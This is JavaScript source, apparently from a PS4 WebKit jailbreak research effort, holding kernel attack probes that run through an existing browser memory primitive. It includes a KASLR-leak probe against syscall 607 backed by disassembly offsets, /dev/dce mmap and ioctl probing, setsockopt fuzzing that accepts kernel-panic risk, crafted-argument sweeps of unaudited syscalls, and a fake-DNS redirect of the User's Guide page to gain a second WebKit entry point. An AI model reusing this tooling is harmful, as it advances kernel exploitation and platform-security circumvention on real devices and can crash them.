      } catch (ex) { hx = "read-ex " + ex.message; }
      syncSay("[dmap2] MAP off=0x" + off.toString(16) + " dump=[" + hx + "]");
      syncSay("[dmap2] SIG off=0x" + off.toString(16) + " elf=" + (sigAt >= 0) +
        (sigAt >= 0 ? " at=0x" + sigAt.toString(16) + " entry=0x" + sigEntry : ""));
    }
  }
  sc(S.close, fd);
  syncSay("[dmap2] DONE");
  return { ok: true };
}

/* ---------------------------------------------------------------- dmap3
 *
 * dmap2 (create, then two extra write-ioctls, then mmap) got uniform EACCES.
 * Static reading of create 0xC0588212 mode 0 shows it DOES register a region:
 * the allocator inside 0xcaba3510 takes the first free slot of the table at
 * 0xffffffffccae4160, allocates one 0x4000 page, and stores
 * {base=page, state=2, obj=softc}; it returns the slot byte offset (0 for slot
 * 0) and the size 0x4000. d_mmap accepts state>=2. So EACCES means the slot was
 * not state>=2 by the time dmap2 mapped -- and the only operations in between
 * were the two setters 0x80088209 / 0x80288208.
 *
 * This probe isolates that: it mmaps IMMEDIATELY after create, before any other
 * ioctl, then repeats the exact same mmaps after firing the two setters. If PRE
 * already fails EACCES, create's registration is not what d_mmap reads. If PRE
 * maps and POST fails, a setter tears the region down.
 *
 * Read-only: one create ioctl (allocates one page), PROT_READ MAP_SHARED only.
 * No payload, no patch, no UAF, no kernel write via any exploit primitive.
 * ------------------------------------------------------------------------ */

export function probeDmap3(ctx) {
  STATE.ctx = ctx;
  syncSay("[dmap3] START -- create then IMMEDIATE mmap, setters after");
  seedStubs();
  const need = [S.open, S.close, S.mmap, S.ioctl];
  const miss = [];
  for (let i = 0; i < need.length; i++) if (!stubFor(need[i])) miss.push(need[i]);
  if (miss.length) { syncSay("[dmap3] BLOCKED no stub " + miss.join(",")); return { ok: false }; }

  const path = cstr("/dev/dce");
  let fd = sc(S.open, path.at, 0).i32;
  if (fd < 0) fd = sc(S.open, path.at, 2).i32;
  syncSay("[dmap3] RV open /dev/dce fd=" + fd + " e=" + host().errno());
  if (fd < 0) return { ok: false };

  const cb = alloc(0x80);
  wipe(cb, 0x80);
  cb.dv.setUint32(0, 0, true);
  cb.dv.setUint32(4, 0x10, true);
  syncSay("[dmap3] ENTER ioctl 0xC0588212 create selector=0x10");
  const crv = sc(S.ioctl, fd, 0xC0588212, cb.at).i32;
  let cpx = "";
  for (let k = 0; k < 24; k++) cpx += ("0" + cb.u8[k].toString(16)).slice(-2);
  syncSay("[dmap3] RV ioctl rv=" + crv + " e=" + host().errno() + " out=[" + cpx + "]");
  const retOff = cb.dv.getUint32(8, true);
  const retSz = cb.dv.getUint32(0x10, true);
  syncSay("[dmap3] OUT offset=0x" + retOff.toString(16) + " size=0x" + retSz.toString(16));

  const dump = function (tag, m) {
    let hx = "";
    try {
      const b = v(m.lo, m.hi);
      for (let k = 0; k < 64; k += 8) {
        const q = host().p.read8(plus(b, k));
        hx += ("00000000" + q.low.toString(16)).slice(-8) +
              ("00000000" + q.hi.toString(16)).slice(-8);
      }
    } catch (e) { hx = "read-ex " + e.message; }
    syncSay("[dmap3] MAP " + tag + " dump=[" + hx + "]");
  };
  const tryMap = function (tag, off) {
    syncSay("[dmap3] ENTER mmap " + tag + " off=0x" + off.toString(16));
    let m;
    try { m = sc(S.mmap, 0, 0x4000, 1, 1, fd, off); }
    catch (e) { syncSay("[dmap3] RV " + tag + " off=0x" + off.toString(16) + " EX " + e.message); return; }
    const va = m.lo >>> 0;
    syncSay("[dmap3] RV " + tag + " off=0x" + off.toString(16) + " va=0x" + va.toString(16) +
      " e=" + host().errno() + " mapped=" + (va !== 0xffffffff));
    if (va !== 0xffffffff) dump(tag + " off=0x" + off.toString(16), m);
  };

  /* Map the slot create just registered (retOff), plus a far free-slot control.
     The region table is kernel .bss and survives across WebProcesses, so the
     returned slot is authoritative -- hardcoding 0 would test the wrong entry
     if an earlier run left slot 0 registered. */
  const FREE = 0x3ffc000;

  /* PRE-SETTER: mmap the registered slot straight after create. */
  tryMap("PRE", retOff);
  tryMap("PRE", FREE);

  /* Fire the two setters dmap2 fired, then repeat the exact same mmaps. */
  const setters = [0x80088209, 0x80288208];
  for (let i = 0; i < setters.length; i++) {
    const b = alloc(0x80);
    wipe(b, 0x80);
    syncSay("[dmap3] ENTER ioctl 0x" + setters[i].toString(16));
    const r = sc(S.ioctl, fd, setters[i], b.at).i32;
    syncSay("[dmap3] RV ioctl 0x" + setters[i].toString(16) + " rv=" + r + " e=" + host().errno());
  }

  tryMap("POST", retOff);
  tryMap("POST", FREE);

  sc(S.close, fd);
  syncSay("[dmap3] DONE");
  return { ok: true };
}

/* --------------------------------------------------------------- auth607
 *
 * READ-ONLY KASLR-leak probe for syscall 607 (get_self_auth_info).
 *
 * Static finding (kernel-bug-research/RESEARCH_REPORT_1.md): the fill helper
 * caa3bdd0 -- whose ONLY caller in the whole 14.04 kernel text is syscall
 * 607 (0xffffffffca886670) -- conditionally leaves bytes of the 0x88-byte
 * kernel stack buffer [rbp-0xa8] uninitialised before
 * copyout(buf, arg1, 0x88) at ca8866f5:
 *   caa3bdd4 movabs rax, 0x3800000000000010
 *   caa3bdde cmp  qword ptr [rdi], rax       ; rdi = cred+0x58 (sceAuthId)
 *   caa3bde1 je   caa3bdea                   ; EQUAL -> SKIP the next store
 *   caa3bde3 mov  qword ptr [rsi], 0         ; offset 0 zeroed only on != path
 *   caa3be7a movzx eax, byte ptr [rsi+0x38]  ; READ before any write
 *   caa3be86 and  qword ptr [rsi+0x28], 0x4000000 ; READ before write
 * Uninitialised kernel stack residue commonly carries kernel pointers.
 *
 * 607 handler signature (ca886670..ca8866f5): rdi = td, rsi = uap.
 *   arg0 = [uap]   -> 0x400-byte copyin INPUT buffer (ca886380)
 *   arg1 = [uap+8] -> 0x88-byte copyout OUTPUT buffer
 * No bit-62 gate on this path: caa3b270 at ca886749 belongs to syscall 613's
 * handler, which starts at ca886720 (after ca886710 ret / ca886720 push rbp).
 *
 * SAFETY: read-only. NO UAF, NO kernel write, NO patch, NO payload, NO device
 * ioctl. Only a normal syscall with valid userland buffers. A nonzero rv or a
 * missing stub is a CLEAN NEGATIVE, never a claim.
 * ------------------------------------------------------------------------ */

function scanPtrs(u8, len) {
  const hits = [];
  for (let o = 0; o + 8 <= len; o++) {
    if (u8[o + 7] !== 0xff || u8[o + 6] < 0x80) continue;
    let nz = false;
    for (let k = 0; k < 6; k++) if (u8[o + k]) { nz = true; break; }
    if (!nz) continue;
    let s = "";
    for (let k = 7; k >= 0; k--) s += ("0" + u8[o + k].toString(16)).slice(-2);
    hits.push({ off: o, q: "0x" + s });
  }
  return hits;
}

export function probeAuth607(ctx) {
  STATE.ctx = ctx;
  syncSay("[auth607] START -- read-only syscall 607 copyout inspection");
  seedStubs();

  const need = [S.getpid, S.mmap];
  const miss = [];
  for (let i = 0; i < need.length; i++) if (!stubFor(need[i])) miss.push(need[i]);
  if (miss.length) {
    syncSay("[auth607] BLOCKED missing base stub " + miss.join(","));
    return { ok: false };
  }

  const found = surfStubScan([607]);
  syncSay("[auth607] stub 607=" + (found[607] ? "yes" : "NO")
    + " window=" + JSON.stringify(STATE.surfScan || {}));
  if (!found[607]) {
    syncSay("[auth607] BLOCKED syscall 607 stub not resolvable in libkernel");
    return { ok: false };
  }

  const IN = alloc(0x400 + 0x40);
  const OUT = alloc(0x88 + 0x40);
  const SENT = 0xcc;

  const dump = function (u8, len) {
    let s = "";
    for (let i = 0; i < len; i++) s += ("0" + u8[i].toString(16)).slice(-2);
    return s;
  };

  const run = function (tag, variant, groom) {
    wipe(IN, IN.u8.length);
    if (variant === 1) IN.dv.setUint32(0, 1, true);
    else if (variant === 2) IN.dv.setUint32(0, 2, true);
    else if (variant === 3) IN.dv.setUint32(0, 0x10, true);
    else if (variant === 4) IN.dv.setUint32(0, 0x88, true);
    OUT.u8.fill(SENT, 0, OUT.u8.length);
    if (groom) { try { sc(S.getpid); } catch (e) {} }
    syncSay("[auth607] ENTER " + tag + " variant=" + variant);
    let rv = -1, err = -1;
    try {
      rv = sc(607, IN.at, OUT.at).i32;
      err = host().errno();
    } catch (e) {
      syncSay("[auth607] RV " + tag + " EX " + (e && e.message ? e.message : String(e)));
      return null;
    }
    const hits = scanPtrs(OUT.u8, 0x88);
    let sentinel = 0;
    for (let i = 0; i < 0x88; i++) if (OUT.u8[i] === SENT) sentinel++;
    let line = "[auth607] RV " + tag + " rv=" + rv + " e=" + err
      + " sentinel_left=" + sentinel + "/136 kptrs=" + hits.length;
    if (hits.length) {
      line += " LEAK";
      for (let h = 0; h < hits.length && h < 6; h++)
        line += " +" + hits[h].off.toString(16) + "=" + hits[h].q;
    }
    syncSay(line);
    syncSay("[auth607] DUMP " + tag + " [" + dump(OUT.u8, 0x88) + "]");
    return { rv: rv, err: err, hits: hits, sentinel: sentinel };
  };

  const results = [];
  for (let v = 0; v <= 4; v++) results.push(run("v" + v, v, false));
  for (let k = 0; k < 3; k++) results.push(run("groom" + k, 0, true));

  let totalHits = 0;
  for (let i = 0; i < results.length; i++)
    if (results[i] && results[i].hits) totalHits += results[i].hits.length;
  syncSay("[auth607] SUMMARY calls=" + results.length + " kptr_hits=" + totalHits
    + (totalHits ? " -- INSPECT /live" : " -- clean negative, no kernel pointers"));
  syncSay("[auth607] DONE (no kernel write, no UAF, no patch, no payload)");
  return { ok: true, kptr_hits: totalHits };
}

export function probeDmap(ctx) {
  STATE.ctx = ctx;
  syncSay("[dmap] START -- read-only /dev/dce mmap, 16KB-aligned offsets");
  seedStubs();
  const need = [S.open, S.close, S.mmap];
  const miss = [];
  for (let i = 0; i < need.length; i++) if (!stubFor(need[i])) miss.push(need[i]);
  if (miss.length) { syncSay("[dmap] BLOCKED no stub " + miss.join(",")); return { ok: false }; }

  const path = cstr("/dev/dce");
  let fd = sc(S.open, path.at, 0).i32;
  if (fd < 0) fd = sc(S.open, path.at, 2).i32;
  syncSay("[dmap] RV open /dev/dce fd=" + fd + " e=" + host().errno());
  if (fd < 0) return { ok: false };

  const offsets = [0, 0x4000, 0x10000, 0x100000, 0x1000000, 0x3ffc000];
  for (let i = 0; i < offsets.length; i++) {
    const off = offsets[i];
    syncSay("[dmap] ENTER mmap(PROT_READ,MAP_SHARED,fd=" + fd + ",off=0x" + off.toString(16) + ")");
    let m;
    try { m = sc(S.mmap, 0, 0x4000, 1, 1, fd, off); }
    catch (e) { syncSay("[dmap] RV off=0x" + off.toString(16) + " EX " + e.message); continue; }
    const va = m.lo >>> 0, hi = m.hi >>> 0;
    const e = host().errno();
    syncSay("[dmap] RV off=0x" + off.toString(16) + " va=0x" + va.toString(16) +
      " hi=0x" + hi.toString(16) + " e=" + e + " mapped=" + (va !== 0xffffffff));
    if (va !== 0xffffffff) {
      let hx = "";
      try {
        const base = v(m.lo, m.hi);
        for (let k = 0; k < 8; k++) {
          const q = host().p.read8(plus(base, k * 8));
          hx += ("00000000" + q.low.toString(16)).slice(-8) +
                ("00000000" + q.hi.toString(16)).slice(-8);
        }
      } catch (ex) { hx = "read-ex " + ex.message; }
      syncSay("[dmap] MAP off=0x" + off.toString(16) + " dump=[" + hx + "]");
    }
  }
  sc(S.close, fd);
  syncSay("[dmap] DONE (read-only; no kernel writes)");
  return { ok: true };
}

export function probeSock(ctx) {
  STATE.ctx = ctx;
  syncSay("[sock] START -- OPERATOR-ACCEPTED KERNEL-PANIC RISK; sync-logged, least->most dangerous");
  seedStubs();
  const need = [S.socket, S.setsockopt, S.close];
  const miss = [];
  for (let i = 0; i < need.length; i++) if (!stubFor(need[i])) miss.push(need[i]);
  if (miss.length) { syncSay("[sock] BLOCKED no stub " + miss.join(",")); return { ok: false }; }

  const SOL_SOCKET = 0xffff, IPPROTO_IP = 0, IPPROTO_IPV6 = 41;
  const SO_REUSEADDR = 4, SO_LINGER = 0x80, SO_SNDBUF = 0x1001, SO_RCVBUF = 0x1002;
  const IP_OPTIONS = 1, IP_HDRINCL = 2;

  syncSay("[sock] ENTER socket(AF_INET=2,SOCK_STREAM=1,0)");
  let fd = sc(S.socket, 2, 1, 0).i32;
  syncSay("[sock] RV socket stream fd=" + fd + " e=" + host().errno());
  if (fd < 0) {
    syncSay("[sock] ENTER socket(AF_INET=2,SOCK_DGRAM=2,0)");
    fd = sc(S.socket, 2, 2, 0).i32;
    syncSay("[sock] RV socket dgram fd=" + fd + " e=" + host().errno());
  }
  if (fd < 0) { syncSay("[sock] BLOCKED socket() denied by sandbox"); return { ok: false }; }

  let n = 0;
  function sop(level, name, len, fill, tag) {
    const b = alloc(len + 16);
    wipe(b, len + 16);
    if (fill === 0xff) b.u8.fill(0xff, 0, len);
    else if (fill === 0x41) b.u8.fill(0x41, 0, len);
    else if (fill === 0x5a) { for (let k = 0; k < len; k++) b.u8[k] = (k * 7 + 3) & 0xff; }
    else if (fill === 1) b.dv.setUint32(0, 1, true);
    n++;
    syncSay("[sock] ENTER #" + n + " " + tag + " level=0x" + level.toString(16) +
      " name=0x" + name.toString(16) + " len=0x" + len.toString(16) + " fill=" + fill);
    let rv;
    try { rv = sc(S.setsockopt, fd, level, name, b.at, len).i32; }
    catch (e) { rv = "EX " + e.message; }
    syncSay("[sock] RV #" + n + " " + tag + " rv=" + rv + " e=" + host().errno());
  }

  syncSay("[sock] STAGE 0 control (expect rv=0)");
  sop(SOL_SOCKET, SO_REUSEADDR, 4, 1, "SO_REUSEADDR-control");

  syncSay("[sock] STAGE 1 zeroed small buffers, invalid level/name");
  sop(SOL_SOCKET, 0x9999, 4, 0, "bad-name-4");
  sop(0x9999, SO_REUSEADDR, 4, 0, "bad-level-4");
  sop(SOL_SOCKET, 0x9999, 16, 0, "bad-name-16");
  sop(IPPROTO_IP, 0x9999, 16, 0, "ip-bad-name-16");

  syncSay("[sock] STAGE 2 oversized optlen on known names");
  sop(SOL_SOCKET, SO_SNDBUF, 0x400, 0x41, "SO_SNDBUF-0x400");
  sop(SOL_SOCKET, SO_RCVBUF, 0x1000, 0x41, "SO_RCVBUF-0x1000");
  sop(SOL_SOCKET, SO_LINGER, 0x1000, 0x41, "SO_LINGER-0x1000");
  sop(SOL_SOCKET, SO_SNDBUF, 0x10000, 0x41, "SO_SNDBUF-0x10000");

  syncSay("[sock] STAGE 3 IP_OPTIONS malformed bytes");
  sop(IPPROTO_IP, IP_OPTIONS, 40, 0xff, "IP_OPTIONS-0xff-40");
  sop(IPPROTO_IP, IP_OPTIONS, 40, 0x5a, "IP_OPTIONS-pattern-40");
  sop(IPPROTO_IP, IP_OPTIONS, 0x1000, 0xff, "IP_OPTIONS-0xff-0x1000");
  sop(IPPROTO_IP, IP_HDRINCL, 0x1000, 0xff, "IP_HDRINCL-0xff-0x1000");

  syncSay("[sock] STAGE 4 IPv6 option handlers, malformed lengths");
  for (const nm of [1, 2, 3, 4, 5]) {
    sop(IPPROTO_IPV6, nm, 0x100, 0x5a, "IPV6-name" + nm + "-0x100");
  }
  sop(IPPROTO_IPV6, 1, 0x10000, 0xff, "IPV6-name1-0x10000");

  sc(S.close, fd);
  syncSay("[sock] DONE -- survived " + n + " calls, no observed kernel panic");
  return { ok: true, calls: n };
}

export function probeLeak2(ctx) {
  STATE.ctx = ctx;
  syncSay("[leak2] START -- 5 seeded syscalls, zeroed args, rv/errno only");
  seedStubs();
  const probes = [
    { n: 592, name: "dynlib_get_list" },
    { n: 664, name: "aio_multi_poll" },
    { n: 663, name: "aio_multi_wait" },
    { n: 662, name: "aio_multi_delete" },
    { n: 669, name: "aio_submit_cmd" },
  ];
  for (let i = 0; i < probes.length; i++) {
    const p = probes[i];
    const st = stubFor(p.n);
    if (!st) { syncSay("[leak2] " + p.name + "(" + p.n + ") stub=MISSING"); continue; }
    const b = alloc(0x100);
    wipe(b, 0x100);
    const cnt = alloc(8);
    syncSay("[leak2] ENTER " + p.name + "(" + p.n + ") zeroed args");
    let rv = "ex";
    try {
      if (p.n === 592) rv = sc(p.n, b.at, 64, cnt.at).i32;
      else rv = sc(p.n, 0, 0, 0, 0, 0).i32;
    } catch (e) { rv = "EX " + e.message; }
    syncSay("[leak2] RV " + p.name + " rv=" + rv + " e=" + host().errno());
  }
  syncSay("[leak2] DONE (reachability only; no kernel writes, no payload)");
  return { ok: true };
}

/* ---------------------------------------------------------------- hunt
 *
 * READ-ONLY kernel-pointer leak hunt. This is the missing piece: with the
 * verified 14.04 image + full offsets, a single leaked kernel pointer gives
 * the KASLR slide. Earlier leak work queried only 4 hardcoded sysctl MIBs
 * and called dynlib_get_list with ZEROED args (output never read).
 *
 * Stages:
 *   H0 resolve CTL_SYSCTL NEXT/NAME2OID constants
 *   H1 walk the sysctl tree (bounded), query each OID, scan for kptrs
 *   H2 numeric MIB sweep: kern.proc.<sub>.<pid> and kern.<x>
 *   H3 named nodes resolved via NAME2OID (pcblist, msgbuf, vmmap, ...)
 *   H4 dynlib_get_list with a REAL buffer + dynlib_get_info per handle
 *   H5 getsockopt sweep (kernel -> user copyout direction)
 *   H6 scan libkernel's mapped image for canonical kernel pointers
 *
 * No kernel writes, no UAF, no payload, no patch. Every query logs a
 * synchronous line. findKptrs-style scan at 8-byte alignment plus a
 * "strong" filter (bytes 5,6,7 == 0xff) to cut false positives.
 * ------------------------------------------------------------------------ */

function huntMib(arr) {
  const b = alloc(arr.length * 4 + 8);
  wipe(b, arr.length * 4 + 8);
  for (let i = 0; i < arr.length; i++) b.dv.setInt32(i * 4, arr[i] | 0, true);
  return b;
}

function huntPtrs(u8, used) {
  const out = [], strong = [];
  for (let o = 0; o + 8 <= used; o += 8) {
    if (u8[o + 7] !== 0xff || u8[o + 6] < 0x80) continue;
    let nz = false;
    for (let k = 0; k < 6; k++) if (u8[o + k]) { nz = true; break; }
    if (!nz) continue;
    let q = "";
    for (let k = 7; k >= 0; k--) q += ("0" + u8[o + k].toString(16)).slice(-2);
    const s = "0x" + q;
    if (out.indexOf(s) < 0) out.push(s);
    if (u8[o + 5] === 0xff && strong.indexOf(s) < 0) strong.push(s);
  }
  return { all: out.slice(0, 12), strong: strong.slice(0, 12), count: out.length };
}

function huntLine(tag, buf, used, rv, e) {
  if (used <= 0) { syncSay("[hunt] " + tag + " rv=" + rv + " e=" + e + " len=0"); return; }
  const h = huntPtrs(buf.u8, used);
  let head = "";
  for (let k = 0; k < 12 && k < used; k++) head += ("0" + buf.u8[k].toString(16)).slice(-2);
  syncSay("[hunt] " + tag + " rv=" + rv + " e=" + e + " len=" + used +
    " head=[" + head + "] hits=" + h.count +
    " strong=[" + h.strong.join(" ") + "] ptrs=[" + h.all.join(" ") + "]");
}

function huntSysctl(mib, buf, lbuf) {
  const name = huntMib(mib);
  lbuf.dv.setUint32(0, buf.u8.length, true);
  const rv = sc(S.sysctl, name.at, mib.length, buf.at, lbuf.at, 0, 0).i32;
  const used = Math.min(lbuf.dv.getUint32(0, true) >>> 0, buf.u8.length);
  return { rv: rv, used: used, e: host().errno() };
}

function huntOidFrom(d, n) {
  const a = [];
  for (let i = 0; i < n; i++) a.push(d.dv.getInt32(i * 4, true));
  return a;
}

function huntHex(hi, lo) {
  return ("00000000" + (hi >>> 0).toString(16)).slice(-8) +
         ("00000000" + (lo >>> 0).toString(16)).slice(-8);
}

/* ---------------------------------------------------------------- hunt2
 * Discriminates the H6 finding. H6 reported 299 kernel-range qwords and 59
 * "strong" ones in libkernel's first 64 KB, but 3.6% density is far too high
 * for real leaked pointers -- x86 code contains many 0xff bytes (e.g. the
 * 7-byte `mov r64,-1` = 48 c7 c0 ff ff ff ff), which also passes the filter.
 * This probe dumps the ACTUAL values so we can tell "clustered real kernel
 * pointers" (shared KASLR slide, small spread, aligned) from "code bytes"
 * (scattered, sign-extended immediates). Also fixes H4, where I forgot that
 * dynlib_get_info requires info[0] = 0x160 (struct size) -- that is why all
 * 8 H4 calls returned EINVAL. Scanning webkitBase is a control: a pure code
 * region should show a similar hit density if H6 is code-byte noise.
 * Read-only. -------------------------------------------------------------- */
/* ---------------------------------------------------------------- storm
 *
 * HIGHEST-RISK companion to the (negative) read-only leak hunt.
 *
 * Two surfaces we NEVER called with crafted args:
 *  S1: 622 ipmimgr -- 31 distinct real selectors in the 0xb2717c jump
 *      table; only op 0/1 were ever probed, with ALL-ZERO args. The handler
 *      does copyin(arg3=ctrl, len<0x41) and copyout(status, arg2). We pass
 *      a real 0x40-byte ctrl buffer and a status buffer, then scan BOTH for
 *      kernel pointers. NOTE: op=1 killed the WebProcess before; console
 *      survived. A kernel panic here is possible. Sync-logged before each.
 *  S2: ~39 ranked UNAUDITED syscalls (601/568/621/629/390/652/165/533/
 *      562/482/45/209/488/22/679/549/538/630/31/32/602/627/487/393/534/
 *      423/312/311/79/392/13/36/484/98/587/637/483/141/359). Statically
 *      audited but NEVER called from the WebProcess with crafted args.
 *
 * Every returned buffer is scanned with huntPtrs. No payload, no patch, no
 * kernel-write primitive. Park the URL before starting so a crash cannot
 * re-fire on restore. RISK: page death or kernel panic; cold boot recovery.
 *
 * ORDERING FIX (storm2): the FIRST storm run placed sel=0x1 SECOND, and that
 * selector is a known WebProcess killer -- the page died there, so 68 of 70
 * calls never ran. Now the 39 syscalls run FIRST, then the 30 SAFE selectors,
 * and the lethal sel=0x1 is called LAST, isolated, so all useful work lands
 * on /live before the page can die.
 * ------------------------------------------------------------------------ */
/* ---------------------------------------------------------------- userguide
 * ALTERNATE WEBKIT ENTRY. PS4 Settings -> User's Guide loads a WebKit page
 * from manuals.playstation.net; a local fake DNS points that name at our PC,
 * so this page runs in the User's Guide WebProcess instead of the Internet
 * Browser's. We do NOT know whether that process shares the browser's WebKit
 * build, offsets, sandbox or credential. This is READ-ONLY recon:
 *   - UA / href / platform / referrer, and whether the primitive came up
 *   - libkernel stub census (is the syscall surface different?)
 *   - numeric sysctl sweep (is pointer scrubbing process-gated, not global?)
 *   - dynlib_get_list / dynlib_get_info (with the H4 info[0]=0x160 fix)
 *   - ONE gated dce READ ioctl 0x40808214 (IOC_OUT 0x80): our browser
 *     WebProcess gets EINVAL(22) because 0x3b3270([td+0x130]) reads bit 62
 *     of td_ucred+0x60 as clear. A different rv here = different privilege.
 * No kernel writes, no UAF, no payload, no patch, no kernel stage.
 * ------------------------------------------------------------------------ */
export function probeUserGuide(ctx) {
  STATE.ctx = ctx;
  syncSay("[ug] START -- User's Guide WebProcess recon (read-only)");
  const ua = (typeof navigator !== "undefined" && navigator.userAgent) || "";
  const href = (typeof location !== "undefined" && location.href) || "";
  const plat = (typeof navigator !== "undefined" && navigator.platform) || "";
  const ref = (typeof document !== "undefined" && document.referrer) || "";
  syncSay("[ug] UA=" + ua);
  syncSay("[ug] HREF=" + href);
  syncSay("[ug] PLATFORM=" + plat + " REFERRER=" + ref);
  syncSay("[ug] CTX p=" + (ctx.p ? "yes" : "no") +
    " off=" + (ctx.off ? Object.keys(ctx.off).length + " keys" : "none") +
    " libkernel=" + (ctx.libkernelBase ? "yes" : "no") +
    " webkit=" + (ctx.webkitBase ? "yes" : "no"));

  seedStubs();
  const NUMS = [622, 601, 568, 621, 629, 390, 652, 165, 533, 562, 482, 45,
    209, 488, 22, 679, 549, 538, 630, 31, 32, 602, 627, 487, 393, 534,
    423, 312, 311, 79, 392, 13, 36, 484, 98, 587, 637, 483, 141, 359,
    S.sysctl, S.dynlib_get_list, S.dynlib_get_info, S.getsockopt,
    S.open, S.close, S.ioctl, S.getpid];
  const miss = surfStubScan(NUMS);
  syncSay("[ug] STUBS requested=" + NUMS.length +
    " missing=" + (miss.length ? miss.join(",") : "none"));

  /* --- numeric sysctl sweep: is scrubbing process-gated? --- */
  if (stubFor(S.sysctl)) {
    let total = 0, hits = 0;
    for (let i = 0; i <= 7; i++) {
      for (let j = 0; j <= 5; j++) {
        const b = alloc(0x200); wipe(b, 0x200);
        const lb = alloc(8); wipe(lb, 8);
        let r;
        try { r = huntSysctl([i, j], b, lb); }
        catch (e) { syncSay("[ug] SYSCTL EX " + i + "." + j + " " + e.message); continue; }
        const used = Math.min(r.used >>> 0, 0x200);
        total++;
        if (huntPtrs(b.u8, used).count) hits++;
        huntLine("ug sysctl " + i + "." + j, b, used, r.rv, r.e);
      }
    }
    syncSay("[ug] SYSCTL total=" + total + " buffers-with-hits=" + hits);
  } else syncSay("[ug] SYSCTL skipped (no stub)");

  /* --- dynlib with the H4 fix --- */
  if (stubFor(S.dynlib_get_list)) {
    const hs = alloc(4 * 0x300); wipe(hs, 4 * 0x300);
    const cn = alloc(8); wipe(cn, 8);
    const dl = sc(S.dynlib_get_list, hs.at, 0x300, cn.at).i32;
    const n = Math.min(cn.dv.getUint32(0, true) >>> 0, 0x300);
    syncSay("[ug] DYNLIB rv=" + dl + " e=" + host().errno() + " count=" + n);
    huntLine("ug dynlib handles", hs, 4 * 0x300, dl, host().errno());
    if (stubFor(S.dynlib_get_info)) {
      for (let i = 0; i < Math.min(n, 8); i++) {
        const h = hs.dv.getInt32(i * 4, true);
        const inf = alloc(0x160); wipe(inf, 0x160);
        inf.dv.setUint32(0, 0x160, true);
        const ir = sc(S.dynlib_get_info, h, inf.at).i32;
        huntLine("ug dynlib info(" + h + ")", inf, 0x160, ir, host().errno());
      }
    }
  } else syncSay("[ug] DYNLIB skipped (no stub)");

  /* --- privilege gate test: bit62-gated dce READ ioctl --- */
  if (stubFor(S.ioctl) && stubFor(S.open) && stubFor(S.close)) {
    const p = cstr("/dev/dce");
    let fd = sc(S.open, p.at, 0).i32;
    if (fd < 0) fd = sc(S.open, p.at, 2).i32;
    syncSay("[ug] DCE open fd=" + fd + " e=" + host().errno());
    if (fd >= 0) {
      const b = alloc(0x100); wipe(b, 0x100);
      syncSay("[ug] DCE ENTER ioctl 0x40808214 (bit62-gated IOC_OUT 0x80)");
      let rv;
      try { rv = sc(S.ioctl, fd, 0x40808214, b.at).i32; }
      catch (e) { rv = "EX " + e.message; }
      syncSay("[ug] DCE RV rv=" + rv + " e=" + host().errno());
      huntLine("ug dce 0x40808214", b, 0x100, rv, host().errno());
      sc(S.close, fd);
    }
  } else syncSay("[ug] DCE skipped (no stubs)");

  syncSay("[ug] DONE");
  return { ok: true };
}

/* ---------------------------------------------------------------- storm3
 *
 * CLEAN RE-RUN of storm2, which died at S1 sel=0x2. The static audit of the
 * two syscalls that actually WROTE into the buffers explains why:
 *   392 = malloc(count*0x10); copyout(count*0x10); with count=0x40 -> 0x400
 *   423 = bzero + copyout 0x4c0 + copyin 0x4c0                  -> 0x4c0
 * storm2's buffers were only 0x200, so BOTH overflowed into the JS heap by
 * 0x200 / 0x2c0 bytes. The sel=0x2 death may therefore be DELAYED HEAP
 * CORRUPTION, not an intrinsically lethal selector. Must be re-tested clean.
 *
 * Fixes:
 *   - every S2 buffer is 0x600 (> max 0x4c0 copyout): no overflow.
 *   - huntLine scans the FULL 0x600 (storm2 only ever saw 0x200).
 *   - dumps up to 12 nonzero qwords past the crafted 0x40 header per syscall,
 *     so anything written in the 0x200..0x4c0 tail is visible.
 *   - ?skip= sieve: window.__AG_STORM3_SKIP is captured by storm3.html BEFORE
 *     jb-g.js parks the URL, and lists hex selectors to omit. Each lethal
 *     selector can be excluded on the next run without a rebuild.
 *   - suspected/known lethals 0x2 and 0x1 are isolated at the very END.
 *
 * storm2's one "hit" pair (0xfffdffffffffffff / 0xfffe000000000002) is
 * NON-CANONICAL under 4-level paging (bits 63:48 = 0xfffd / 0xfffe, not
 * 0xffff), so it cannot be a kernel pointer. Recorded as constants/stack
 * residue. No payload, no patch, no kernel-write primitive, no UAF.
 * RISK: crafted args to 39 syscalls + 29 selectors -- page death or panic.
 * ------------------------------------------------------------------------ */
function storm3Skip() {
  const raw = (typeof window !== "undefined" && window.__AG_STORM3_SKIP) || "";
  const out = {};
  String(raw).split(",").forEach(function (s) {
    const t = s.trim().replace(/^0x/i, "");
    if (!t) return;
    const n = parseInt(t, 16);
    if (!isNaN(n)) out[n] = 1;
  });
  return out;
}

function storm3Changed(buf, len) {
  const out = [];
  for (let o = 0x40; o + 8 <= len; o += 8) {
    let nz = false;
    for (let k = 0; k < 8; k++) if (buf.u8[o + k]) { nz = true; break; }
    if (!nz) continue;
    let q = "";
    for (let k = 7; k >= 0; k--) q += ("0" + buf.u8[o + k].toString(16)).slice(-2);
    out.push("+" + o.toString(16) + "=0x" + q);
    if (out.length >= 12) break;
  }
  return out;
}

export function probeStorm3(ctx) {
  STATE.ctx = ctx;
  syncSay("[storm3] START clean re-run: 0x600 buffers (no overflow) + selector sieve");
  seedStubs();

  const UNAUDITED = [601, 568, 621, 629, 390, 652, 165, 533, 562, 482, 45,
    209, 488, 22, 679, 549, 538, 630, 31, 32, 602, 627, 487, 393, 534,
    423, 312, 311, 79, 392, 13, 36, 484, 98, 587, 637, 483, 141, 359];
  const SELS_SAFE = [0, 3, 4, 5, 0x10, 0x100, 0x102, 0x104, 0x106, 0x107,
    0x120, 0x121, 0x122, 0x123, 0x124, 0x125, 0x126, 0x127, 0x128, 0x129,
    0x12a, 0x12b, 0x12d, 0x12e, 0x12f, 0x130, 0x131, 0x132, 0x133];
  const TAIL = [0x2, 0x1];
  const skip = storm3Skip();
  syncSay("[storm3] skip=[" + Object.keys(skip).map(function (k) {
    return "0x" + (+k).toString(16);
  }).join(" ") + "] buf=0x600");

  surfStubScan([622].concat(UNAUDITED));

  /* --- S2 FIRST: 0x600 buffers, full-length scan --- */
  syncSay("[storm3] S2 unaudited syscall sweep (" + UNAUDITED.length + ") FIRST");
  for (let i = 0; i < UNAUDITED.length; i++) {
    const num = UNAUDITED[i];
    const st = stubFor(num);
    if (!st) { syncSay("[storm3] S2 sys " + num + " stub missing"); continue; }
    const buf = alloc(0x600); wipe(buf, 0x600);
    for (let k = 0; k < 0x40; k += 8) buf.dv.setUint32(k, 0x40 + k, true);
    syncSay("[storm3] S2 ENTER sys=" + num);
